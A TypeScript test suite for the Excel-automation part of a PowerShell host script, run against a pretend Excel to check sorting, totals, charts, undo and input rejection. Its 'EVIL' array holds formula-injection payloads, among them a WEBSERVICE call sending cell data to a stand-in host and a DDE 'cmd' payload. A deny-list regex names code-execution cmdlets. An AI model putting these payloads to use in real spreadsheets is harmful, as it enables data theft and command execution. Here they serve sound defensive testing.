/**
 * The office part of server/tools/os/host.ps1, run by a real PowerShell against a pretend Excel (pretend-excel.cs). It shows that the script does what it says, that nothing from outside becomes a formula, a member or a path, and that it takes its changes back.
 * It does not show how Microsoft's Excel answers: that is tests/windows/office-live.ts, on the laptop. Where there is no PowerShell 7 (PWSH=<file> names one), only the text of the script is checked.
 */
import assert from 'node:assert/strict';
import { execFileSync, spawn, type ChildProcess } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import readline from 'node:readline';
import { after, before, test } from 'node:test';
import { tempDir } from '../helpers.ts';

const host = fs.readFileSync(path.join(import.meta.dirname, '../../server/tools/os/host.ps1'), 'utf8'), part = host.slice(host.indexOf('# office-begin'), host.indexOf('# office-end'));
const pwsh = ((): string | undefined => { for (const f of [process.env.PWSH, 'pwsh']) if (f) try { execFileSync(f, ['-NoProfile', '-Command', '1'], { stdio: 'ignore', timeout: 30_000 }); return f; } catch { /* the next */ } return undefined; })(), skip = pwsh ? false : 'needs PowerShell 7 (PWSH=<file>)';
type Said = { did: Record<string, any>[]; stop?: { at: number; code: string; say: string; left: boolean; raw?: boolean } }; // eslint-disable-line @typescript-eslint/no-explicit-any
type Out = { said: Said[]; cells: Record<string, string>; red: string[]; log: string[]; charts: { name: string; title: string; type: number; series: string[] }[]; fail?: string };
let p: ChildProcess | undefined, next: ((l: string) => void) | undefined; const FOOD = [['Item', 'Price'], ['Rice', 60], ['Milk', 30], ['Tea', 250], ['Ghee', 600], ['Salt', 20]];
before(() => { if (!pwsh) return; const f = path.join(tempDir(), 'office.ps1'); fs.writeFileSync(f, part); p = spawn(pwsh, ['-NoProfile', '-File', path.join(import.meta.dirname, 'pretend.ps1'), f, path.join(import.meta.dirname, 'pretend-excel.cs')], { stdio: ['pipe', 'pipe', 'inherit'] }); readline.createInterface({ input: p.stdout! }).on('line', (l) => next?.(l)); });
after(() => { p?.kill(); });
/** Each entry of `ask` is a list of operations, or something that happens in between: {poke:[row, column, value]}, {editing:true}, {break:'sort'}, {fill:'A3:B3'}, {last:n} = takes back what the operation n of the answer before did. */
const play = async (ask: unknown[], rows: unknown[][] = FOOD): Promise<Out> => {
  const args = (ops: unknown): object => ({ app: 'excel', hwnd: 7, ops }), l = JSON.stringify({ rows, ask: ask.map((a) => (Array.isArray(a) ? args(a) : (a as { last?: number }).last !== undefined ? { last: (a as { last: number }).last, args: args([{ op: 'undo', id: 0 }]) } : a)) });
  const r = JSON.parse(await new Promise<string>((ok) => { next = ok; p!.stdin!.write(l + '\n'); })) as Out; assert.equal(r.fail, undefined); return r;
};
const SORT = { op: 'sort', area: [2, 1, 6, 2], by: 2, down: false }, SUM = { op: 'sum', fn: 'sum', col: 2, from: 2, to: 6, row: 7, label: 'Total', labelCol: 1 }, CHART = { op: 'chart', kind: 'column', labels: 1, values: [2], head: 1, from: 2, to: 6, right: 2, top: 1, title: 'Price by Item' };

test('the script itself: a closed list, for Windows PowerShell 5.1, and nothing in it that runs code from outside', () => {
  assert.match(host, /\nparam\(\[switch\]\$Office\)\n/); assert.ok(part.length > 5000); assert.doesNotMatch(part, /[^\x00-\x7f]/, 'PowerShell 5.1 reads this file in the old character set');
  for (const no of [/Invoke-Expression|\biex\b|Invoke-Command|\[scriptblock\]|\.Invoke\(|InvokeMember|Add-Member/i, /New-Object\s+-ComObject|CreateObject/i, /\.(Run|RunAuto\w*|Quit|OnTime|OnKey|SendMail|SendForReview|FollowHyperlink|DDEInitiate|DDEExecute|RegisterXLL|Kill|VBProject|VBE|AddIns|QueryTables|Connections|Password|Protect|Unprotect|Hyperlinks)\b/i, /Remove-Item|\bdel\b|\brm\b|Start-Process|Invoke-Web/i, /\$[\w.]+\.\$\w|\.\(\$|\."\$/, /\?\?|\?\.|&&|\|\|| -Parallel|ForEach-Object -|\?\s*:\s/]) assert.doesNotMatch(part.replace(/^Add-Type -TypeDefinition @'[\s\S]*?^'@/gm, '').replace(/#.*$/gm, '').replace(/ShowSettings\.Run\(\)/g, ''), no, String(no));
  for (const [cs] of part.matchAll(/^Add-Type -TypeDefinition @'[\s\S]*?^'@/gm)) assert.doesNotMatch(cs, /=>\s*[^;]*\bvar\s*\(|[(\s,+=]\$"|nameof\(|\?\.\w|out var /, 'C# 5 is all PowerShell 5.1 compiles');
});
test('one order: sorted with every row whole, a total by our own formula, a chart of the right cells', { skip }, async () => {
  const r = await play([[{ op: 'facts' }], [SORT, SUM, CHART]]), t = r.said[0]!.did[0]!.tables[0]; assert.deepEqual([t.head, t.from, t.to, t.cols.map((c: { name: string; kind: string }) => `${c.name}:${c.kind}`)], [1, 2, 6, ['Item:text', 'Price:number']]);
  assert.equal(r.said[1]!.stop, undefined); assert.deepEqual([r.cells.A2, r.cells.B2, r.cells.A6, r.cells.B6, r.cells.A7, r.cells.B7], ['Salt', '20', 'Ghee', '600', 'Total', '=SUM(B2:B6)']); assert.equal(r.said[1]!.did[1]!.value, 960); assert.deepEqual(r.charts, [{ name: 'Jarvis chart 1', title: 'Price by Item', type: 51, series: ["='Sheet1'!$B$1"] }]);
});
test('taken back one after the other, with the looks of the rows; not when the owner changed something since', { skip }, async () => {
  const all = await play([{ fill: 'A3:B3' }, [SORT, SUM, CHART], { last: 2 }]); assert.deepEqual(all.said[1]!.did.length, 1); assert.equal(all.charts.length, 0);
  const sort = await play([{ fill: 'A3:B3' }, [SORT], { last: 0 }]); assert.equal(sort.said[1]!.stop, undefined); assert.deepEqual([1, 2, 3, 4, 5, 6].map((i) => sort.cells[`A${i}`]), FOOD.map((x) => x[0])); assert.deepEqual(sort.red, ['A3', 'B3']); assert.ok(!Object.keys(sort.cells).some((k) => k.startsWith('C')), 'the helping column is gone');
  const sum = await play([[SUM], { last: 0 }]); assert.ok(!('A7' in sum.cells) && !('B7' in sum.cells)); const own = await play([[SORT], { poke: [3, 1, 'Mine'] }, { last: 0 }]); assert.equal(own.said[1]!.stop?.code, 'changed'); assert.equal(own.cells.A3, 'Mine'); const own2 = await play([[SUM], { poke: [7, 2, 5] }, { last: 0 }]); assert.equal(own2.said[1]!.stop?.code, 'changed'); assert.equal(own2.cells.B7, '5');
  const full = [['a', 'n', 'x'], ['b', 2, 'x'], ['a', 1, 'x'], ['c', 3, 'x']], tight = await play([[{ op: 'sort', area: [2, 1, 4, 2], by: 2, down: false }], { last: 0 }], full); assert.equal(tight.said[1]!.stop, undefined); assert.deepEqual([tight.cells.A2, tight.cells.A3], ['b', 'a']); assert.equal((await play([{ fill: 'A3:B3' }, [{ op: 'sort', area: [2, 1, 4, 2], by: 2, down: false }]], full)).said[0]!.stop?.code, 'noundo', 'no free column beside it, and rows that look different');
});
test('a cell being edited, a wrong window, a full cell: nothing is touched, and it says which', { skip }, async () => {
  const busy = await play([{ editing: true }, [SORT]]); assert.deepEqual([busy.said[0]!.stop?.code, busy.said[0]!.stop?.at, busy.said[0]!.stop?.left], ['busy', 0, false]); assert.equal(busy.cells.A2, 'Rice');
  const full = await play([{ poke: [7, 2, 'mine'] }, [SUM]]); assert.equal(full.said[0]!.stop?.code, 'full'); assert.equal(full.cells.B7, 'mine'); assert.equal((await play([{ protect: true }, [SUM]])).said[0]!.stop?.code, 'cannot');
  const loose = await play([{ poke: [3, 2, "'30"] }, [SUM]]); assert.match(loose.said[0]!.stop!.say, /1 of those cells hold a number as text/); assert.ok(!('B7' in loose.cells));
});
test('what goes wrong half way is seen and taken back', { skip }, async () => {
  for (const b of ['sort', 'lost']) { const r = await play([{ break: b }, [SORT]]); assert.deepEqual([r.said[0]!.stop?.code, r.said[0]!.stop?.left], ['check', false], b); assert.deepEqual([r.cells.A2, r.cells.B2, r.cells.A6], ['Rice', '60', 'Salt'], b); }
  const sum = await play([{ break: 'sum' }, [SUM]]); assert.deepEqual([sum.said[0]!.stop?.code, sum.said[0]!.stop?.left], ['check', false]); assert.ok(!('B7' in sum.cells) && !('A7' in sum.cells)); const c = await play([{ break: 'chart' }, [SORT, CHART]]); assert.deepEqual([c.said[0]!.did.length, c.said[0]!.stop?.at, c.said[0]!.stop?.left, c.charts.length], [1, 1, false, 0]);
});
test('a total under a real Excel table stays outside it', { skip }, async () => { const r = await play([{ list: 'A1:B6' }, [SUM]]); assert.equal(r.said[0]!.stop, undefined, r.said[0]!.stop?.say); assert.equal(r.cells.B7, '=SUM(B2:B6)'); });

const EVIL = ['=WEBSERVICE("http://x/?"&A1)', '=HYPERLINK("http://x","a")', "=cmd|'/c calc'!A1", '+1+1', '-2', '@SUM(A1)', "='[other.xlsx]S'!A1", '\t=1+1', '\n=1', 'B2:B6)+WEBSERVICE("x")', '$(calc)', "'); calc #", '\u0000=1'];
test('no value becomes a formula, a member or a place: every field of every operation', { skip }, async () => {
  const bases: Record<string, unknown>[] = [SORT, SUM, CHART, { op: 'undo', id: 1 }], ours = /^formula =(SUM|AVERAGE|MAX|MIN|COUNT)\(B2:B6\)$/;
  for (const v of EVIL) for (const b of bases) for (const k of Object.keys(b)) {
    const tries = [{ ...b, [k]: v }, { ...b, [k]: { Quit: 1 } }, ...(Array.isArray(b[k]) ? [{ ...b, [k]: (b[k] as unknown[]).map((x, i) => (i ? x : v)) }] : [])], r = await play(tries.map((t) => [t]));
    for (const [i, s] of r.said.entries()) if (k !== 'down' && k !== 'strong' && (!(k === 'label' || k === 'title') || i)) assert.ok(s.stop, `${b.op as string}.${k} = ${JSON.stringify(tries[i]![k])}`); for (const l of r.log) assert.match(l, ours, `${b.op as string}.${k}`); assert.ok(r.charts.every((c) => !/^[=+@-]/.test(c.title)));
  }
  const label = await play([[{ ...SUM, label: '=1+1' }]]); assert.equal(label.cells.A7, '=1+1'); assert.deepEqual(label.log, ['formula =SUM(B2:B6)'], 'it is a text that looks like a formula');
  for (const op of ['Quit', 'run', 'facts ', 'SORT', 'excel sort', "sort' {", '']) assert.equal((await play([[{ ...SORT, op }]])).said[0]!.stop?.code, 'cannot', op);
});
